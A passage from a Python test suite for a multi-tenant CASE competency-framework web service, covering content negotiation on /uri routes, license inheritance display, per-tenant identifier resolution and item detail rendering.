        assert resp.headers["location"] == (f"/{tenant.id}/ims/case/v1p1/CFItemTypes/{item_type.identifier}")

    async def test_html_accept_returns_html(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(
            f"/{tenant.id}/uri/{sample_document.identifier}",
            headers={"Accept": "text/html"},
        )
        assert resp.status_code == 200
        assert "text/html" in resp.headers["content-type"]

    async def test_browser_accept_returns_html(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """A typical browser Accept (text/html + */*) MUST return HTML."""
        resp = await db_client.get(
            f"/{tenant.id}/uri/{sample_document.identifier}",
            headers={
                "Accept": ("text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
            },
        )
        assert resp.status_code == 200
        assert "text/html" in resp.headers["content-type"]

    async def test_wildcard_accept_returns_html(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(
            f"/{tenant.id}/uri/{sample_document.identifier}",
            headers={"Accept": "*/*"},
        )
        assert resp.status_code == 200

    async def test_rubric_criterion_falls_through_to_html(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """CFRubricCriterion has no individual CASE API endpoint — keep HTML."""
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            title="R",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()
        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=uuid.uuid4(),
            uri="u",
            category="C",
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()

        resp = await db_client.get(
            f"/{tenant.id}/uri/{criterion.identifier}",
            headers={"Accept": "application/json"},
        )
        assert resp.status_code == 200
        assert "text/html" in resp.headers["content-type"]

    async def test_missing_resource_with_json_accept_returns_404(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
    ):
        """Unknown UUID with JSON Accept MUST 404, not 303 to a dead URL."""
        resp = await db_client.get(
            f"/{tenant.id}/uri/99999999-9999-9999-9999-999999999999",
            headers={"Accept": "application/json"},
        )
        assert resp.status_code == 404


class TestLicenseInheritance:
    """Effective license display: own license takes precedence, otherwise inherit from document."""

    async def _make_license(self, db_session: AsyncSession, tenant: Tenant, title: str) -> CFLicense:
        lic = CFLicense(
            tenant_id=tenant.id,
            identifier=uuid.uuid4(),
            uri="https://example.com/license/x",
            title=title,
            description=f"{title} desc",
            license_text=f"{title} full text",
            last_change_date_time=NOW,
        )
        db_session.add(lic)
        await db_session.flush()
        return lic

    async def test_cf_item_inherits_doc_license_when_no_own(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        lic = await self._make_license(db_session, tenant, "Doc-CC-BY")
        sample_document.cf_license_id = lic.id
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            full_statement="An item",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{item.identifier}")
        assert resp.status_code == 200
        assert "Doc-CC-BY" in resp.text
        assert "ドキュメントから継承" in resp.text  # inheritance badge (Japanese)

    async def test_cf_item_uses_own_license_without_badge(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        doc_lic = await self._make_license(db_session, tenant, "Doc-CC-BY")
        item_lic = await self._make_license(db_session, tenant, "Item-CC-BY-NC")
        sample_document.cf_license_id = doc_lic.id
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            full_statement="An item",
            cf_license_id=item_lic.id,
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{item.identifier}")
        assert resp.status_code == 200
        assert "Item-CC-BY-NC" in resp.text
        # Doc license is NOT shown when item has its own
        assert "Doc-CC-BY" not in resp.text
        assert "ドキュメントから継承" not in resp.text

    async def test_cf_association_inherits_doc_license(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        lic = await self._make_license(db_session, tenant, "Doc-CC-BY")
        sample_document.cf_license_id = lic.id
        assoc = CFAssociation(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            association_type="isChildOf",
            origin_node_uri="ou",
            origin_node_identifier=str(uuid.uuid4()),
            destination_node_uri="du",
            destination_node_identifier=str(uuid.uuid4()),
            last_change_date_time=NOW,
        )
        db_session.add(assoc)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{assoc.identifier}")
        assert resp.status_code == 200
        assert "Doc-CC-BY" in resp.text
        assert "ドキュメントから継承" in resp.text

    async def test_cf_rubric_inherits_doc_license(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        lic = await self._make_license(db_session, tenant, "Doc-CC-BY")
        sample_document.cf_license_id = lic.id
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            title="Test Rubric",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{rubric.identifier}")
        assert resp.status_code == 200
        assert "Doc-CC-BY" in resp.text
        assert "ドキュメントから継承" in resp.text

    async def test_no_license_anywhere_renders_nothing(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            full_statement="An item",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{item.identifier}")
        assert resp.status_code == 200
        # No license label/badge anywhere
        assert "ライセンス URI" not in resp.text
        assert "ドキュメントから継承" not in resp.text


class TestUriCrossTenantCriterion:
    """After relaxing the criterion/level unique constraint to be parent-scoped,
    the same criterion identifier can exist in multiple tenants. /uri resolution
    must still return THIS tenant's resource and must not raise
    MultipleResultsFound."""

    async def _make_rubric_with_criterion(self, db_session, tenant_id, crit_ident, level_ident):
        doc = CFDocument(
            tenant_id=tenant_id,
            identifier=uuid.uuid4(),
            uri=f"https://example.com/{tenant_id}/doc",
            title="Doc",
            last_change_date_time=NOW,
        )
        db_session.add(doc)
        await db_session.flush()
        rubric = CFRubric(
            tenant_id=tenant_id,
            cf_document_id=doc.id,
            identifier=uuid.uuid4(),
            uri="u",
            title="R",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()
        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=crit_ident,
            uri="u",
            category="Quality",
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()
        level = CFRubricCriterionLevel(
            cf_rubric_criterion_id=criterion.id,
            identifier=level_ident,
            uri="u",
            last_change_date_time=NOW,
        )
        db_session.add(level)
        await db_session.flush()
        return criterion, level

    async def test_same_identifier_resolves_per_tenant(self, db_session: AsyncSession, tenant: Tenant):
        TENANT_B = uuid.UUID("22222222-2222-2222-2222-222222222222")
        db_session.add(Tenant(id=TENANT_B, name="Tenant B", is_private=False))
        await db_session.flush()

        crit_ident = uuid.uuid4()
        level_ident = uuid.uuid4()
        crit_a, level_a = await self._make_rubric_with_criterion(db_session, tenant.id, crit_ident, level_ident)
        crit_b, level_b = await self._make_rubric_with_criterion(db_session, TENANT_B, crit_ident, level_ident)
        assert crit_a.id != crit_b.id  # two distinct rows, same identifier

        # Tenant A resolves to A's criterion (no MultipleResultsFound).
        res_a = await uri_service.find_resource_by_identifier(db_session, tenant.id, crit_ident)
        assert res_a is not None and res_a.resource_type == "CFRubricCriterion"
        assert res_a.resource.id == crit_a.id

        # Tenant B resolves to B's criterion.
        res_b = await uri_service.find_resource_by_identifier(db_session, TENANT_B, crit_ident)
        assert res_b is not None and res_b.resource.id == crit_b.id

        # Same for levels.
        lvl_a = await uri_service.find_resource_by_identifier(db_session, tenant.id, level_ident)
        assert lvl_a is not None and lvl_a.resource_type == "CFRubricCriterionLevel"
        assert lvl_a.resource.id == level_a.id
        lvl_b = await uri_service.find_resource_by_identifier(db_session, TENANT_B, level_ident)
        assert lvl_b is not None and lvl_b.resource.id == level_b.id


class TestUriDetailRelatedGroupsAndChips:
    """Item detail page: outgoing related associations are grouped by
    CFAssociationGrouping (Essential / Optional), and concept keywords render
    as one chip per list element."""

    async def test_related_grouped_and_concept_chips(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        occ = uuid.uuid4()
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=occ,
            uri="https://example.com/occ",
            full_statement="ski lift operator",
            concept_keywords=["ski lift mechanic", "alpine ops"],
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        essential = CFAssociationGrouping(
            tenant_id=tenant.id,
            identifier=uuid.uuid4(),
            uri="https://example.com/g/ess",
            title="Essential skill",
            last_change_date_time=NOW,
        )
        optional = CFAssociationGrouping(
            tenant_id=tenant.id,
            identifier=uuid.uuid4(),
            uri="https://example.com/g/opt",
            title="Optional skill",
            last_change_date_time=NOW,
        )
        db_session.add_all([essential, optional])
        await db_session.flush()

        def _assoc(dest_title, grouping):
            dest = uuid.uuid4()
            return CFAssociation(
                tenant_id=tenant.id,
                cf_document_id=sample_document.id,
                identifier=uuid.uuid4(),
                uri=f"https://example.com/a/{dest}",
                association_type="isRelatedTo",
                origin_node_uri=item.uri,
                origin_node_identifier=str(occ),
                destination_node_uri=f"https://example.com/uri/{dest}",
                destination_node_identifier=str(dest),
                destination_node_title=dest_title,
                cf_association_grouping_id=grouping.id,
                last_change_date_time=NOW,
            )

        db_session.add_all(
            [
                _assoc("install lift controller", essential),
                _assoc("lift safety legislation", optional),
            ]
        )
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{occ}")
        assert resp.status_code == 200
        # Grouping headings + related skill names.
        assert "Essential skill" in resp.text
        assert "Optional skill" in resp.text
        assert "install lift controller" in resp.text
        assert "lift safety legislation" in resp.text
        # Concept keywords as chips: each list element present, NOT space-split.
        assert "ski lift mechanic" in resp.text
        assert "alpine ops" in resp.text


class TestUriDetailNotesAltLabel:
    async def test_item_notes_and_alt_label_rendered(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        db_session.add(
            CFItem(
                tenant_id=tenant.id,
                cf_document_id=sample_document.id,
                identifier=ident,
                uri="https://example.com/item",
                full_statement="Stmt",
                alternative_label="alt label value",
                notes="some notes value",
                last_change_date_time=NOW,
                depth=0,
            )
        )
        await db_session.flush()
        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        assert "alt label value" in resp.text
        assert "some notes value" in resp.text
